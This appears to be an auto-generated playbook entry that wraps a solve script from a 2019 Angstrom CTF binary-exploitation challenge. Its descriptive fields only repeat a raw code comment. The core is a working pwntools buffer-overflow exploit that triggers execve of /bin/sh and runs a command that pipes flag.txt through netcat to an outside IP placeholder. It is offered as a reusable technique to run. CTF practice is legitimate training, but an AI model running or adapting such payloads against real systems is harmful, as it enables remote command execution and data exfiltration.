# server

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5181F5344711FDD`
> Repository: justcatthefish/ctf-writeups
> Original path: 2019-04-25-Angstrom2019/pwn/server/solve.py
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/pwn/server/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2019 04 25 Angstrom 2019
**Difficulty:** 

## Description

4B buf addr = 0x402010 fd addr  = 0x402810 FILL

## Concept

4B buf addr = 0x402010 fd addr  = 0x402810 FILL

## Objective

Use the documented server script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- server
- binary_exploitation

## Tools

netcat, pwntools

## Phases

### analysis: Review the documented script

4B buf addr = 0x402010 fd addr  = 0x402810 FILL

**Expected:** The script's inputs and assumptions match the target.

### exploitation: server

Run the documented server script with challenge-specific values.

```python
from pwn import *

if args['LOCAL']:
    io = remote('127.0.0.1', 19303)
else:
    io = remote('shell.actf.co', 19303)

# 4B 
io.send('GET ')

sys_execve = 59
fd = 0x402100
count = 0xffffffffffffffbc + 3# so we get execve

# buf addr = 0x402010 
# fd addr  = 0x402810
# FILL
payload = 'a'*240
payload += '/bin/sh\x00'  # AT 0x402100
payload += '-c' + '\x00'*6
payload += 'cat${IFS}flag.txt|nc${IFS}{target_ip}${IFS}4444\x00' # we couldnt make spaces...
payload += cyclic(2048,n=8)[:2048-len(payload)]
payload += p64(fd)        # execve's path argument // also crashes write
payload += p64(count)     # this will make us sys_execve later
payload += p64(0x402100)  # ARGV[0] for execve is here!
payload += p64(0x402108)  # ARGV[0] continuation for execve is here!
payload += p64(0x402110)  # ARGV[0] continuation for execve is here!
payload += p64(0)         # ARGV[1] == NULL
payload += ' '            # trigger exploit

io.sendline(payload)
io.recvuntil('HTTP/1.1 200 OK')

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2019-04-25-Angstrom2019/pwn/server/solve.py`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/pwn/server/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
